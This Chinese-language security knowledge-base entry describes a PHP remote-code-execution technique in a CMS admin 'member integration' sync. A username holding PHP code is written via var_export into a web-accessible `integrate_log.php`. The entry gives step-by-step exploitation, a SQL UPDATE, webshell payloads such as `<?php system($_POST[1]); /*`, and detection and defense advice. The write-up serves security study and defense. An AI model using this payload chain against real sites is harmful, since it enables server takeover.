---
id: web-php-rce-member-integrate-sync-ignorelist-username-log-webshell
title: 后台会员整合 sync 把 flag=4 用户名 var_export 写入 data 目录 .php 日志：用户名注入 PHP 代码直接访问执行
type: scenario
domain: web
path: web/php/rce
technique: member-integrate-sync-ignorelist-username-var-export-log-webshell
tags:
- php
- rce
- cms
- backend
- log-poisoning
- var-export
- file-write
- webshell
- code-injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1233
  verified_at: '2026-12-14T08:23:55+08:00'
  notes: 已对照原文全文与10张图核对；修正日志文件名为 integrate_log.php，与原文代码及截图一致；写日志、SQL 置 flag、phpinfo 回显均有截图确认
url: /docs/web/php/rce/web-php-rce-member-integrate-sync-ignorelist-username-log-webshell/
draft: false
kb_aliases:
- 会员整合日志写马
- integrate.php act=sync getshell
- ignore_list 用户名代码注入
- 数据库用户名写入 php 日志
- var_export 用户名日志 webshell
---

## 一句话结论

后台「会员整合」的同步功能（`admin/integrate.php?act=sync`）把 users 表中 `flag=4` 的用户名列表经 `var_export` 拼进日志字符串，并用 `fopen/fwrite` 写入 data 目录下固定命名、Web 可访问的 `integrate_log.php` 日志文件；用户名入库时未过滤，攻击者把 `<?php ... /*` 注册为用户名并把该行 flag 置 4（后台自带 SQL 查询功能直接 UPDATE，或借会员合并流程置位），触发 sync 后直接请求该日志文件即执行 PHP 代码。

## 原理

- 写入点（后台整合同步分支）：`$fp = @fopen(ROOT_PATH . DATA_DIR . '/integrate' . $_SESSION['code'] . '_log.php', 'wb');`，随后 `$log .= '$ignore_list=' . var_export($ignore_list, true) . ';';`，最后 `fwrite($fp, $log); fclose($fp);`。文件后缀固定 `.php`，目录为 `ROOT_PATH . DATA_DIR`（data 目录，通常在 Web 根下可直接访问）；`$_SESSION['code']` 默认空，文件名可预测（代码拼出 `data/integrate_log.php`）。
- 数据来源：`act=sync` 且 `$task_ignore > 0` 时执行 `SELECT user_name FROM users WHERE flag = 4`，结果作为 `$ignore_list`。用户名即数据库可控字段，注册/会员管理时未做 PHP 标签过滤。
- 为什么能执行：`var_export` 只是把数组导出为 PHP 代码文本，字符串用单引号包裹但内容原样保留；用户名 `<?php phpinfo(); /*` 落盘后，`<?php` 开启代码段，`/*` 块注释吞掉 var_export 生成的收尾 `',\n);`，文件整体成为合法 PHP 脚本。日志文件本身位于 Web 可访问目录且扩展名 `.php`，请求即被 PHP 解析。
- `'wb'` 模式每次覆盖写入，结果稳定可复现，无追加噪声问题。

## 触发条件

- 能进入后台调用 `admin/integrate.php?act=sync` 与数据库管理（SQL 查询）功能；或具备前台注册能力并能通过会员整合合并流程把目标账号 flag 置为 4。
- data 目录在 Web 根下且可写，Web 服务器未禁止该目录解析 PHP。
- users 表存在 `flag=4` 且 user_name 含 payload 的行。

## 利用步骤

1. 前台注册（或后台添加）用户名为 `<?php phpinfo(); /*`（可用 `<?php system($_POST[1]); /*` 等短 payload）。
2. 后台「数据库管理 → SQL 查询」执行 `UPDATE users SET flag = 4 WHERE user_name = '<?php phpinfo(); /*'`；替代路径：使用会员整合功能合并外部商城会员数据，使问题用户进入忽略名单，由业务流程把 flag 置 4。
3. 访问 `http://target/admin/integrate.php?act=sync`，程序把 flag=4 的用户名列表写入 `data/integrate_log.php`。
4. 请求 `http://target/data/integrate_log.php`，PHP 解析执行 payload。

## PoC

最小 payload（用户名）：`<?php phpinfo(); /*`

写入后的日志文件内容形如：

```
$del_list='';$rename_list='';$ignore_list=array (
  0 => '<?php phpinfo(); /*',
);
```

`/*` 注释掉 var_export 产生的尾部语法，使文件成为可解析的 PHP 脚本。原文截图确认访问该文件回显 phpinfo。

## 变体与关联

- 置位通道有两种：后台 SQL 执行功能直接 UPDATE（最简）；或走会员整合业务流（自建同款商城构造会员、合并时出错被忽略，flag 置 4），后者只需低权限即可完成置位。
- payload 需配合 var_export 的单引号包裹：用 `/*` 吞尾，避免单引号与分号问题；若用户名过滤了空格/尖括号需另找闭合方式。
- 同类 sink 对照：应用把可控数据写入 Web 目录 `.php` 日志（请求参数写 error_log、数据库 general_log 写马）与本案（数据库字段经 var_export 写固定名日志）入口不同，检测思路一致。

## 检测与防御

- 用户名等入库字段过滤 `<?`、`?>` 等 PHP 标签；任何要落盘为 PHP 文件的字符串都不能原样写入。
- 日志文件不使用 `.php` 后缀、不放在 Web 根内；data 等目录禁止脚本解析（`php_admin_flag engine off` / 服务器规则）。
- 后台 SQL 查询执行功能应移除或严格白名单化；审计 `fwrite`/`file_put_contents` 到 `.php` 文件的代码路径。
- 检测：data 目录出现 `integrate_*_log.php` 且内容含 `<?php`；users.user_name 含 `<?`；后台 SQL 语句中出现 `UPDATE users SET flag`。
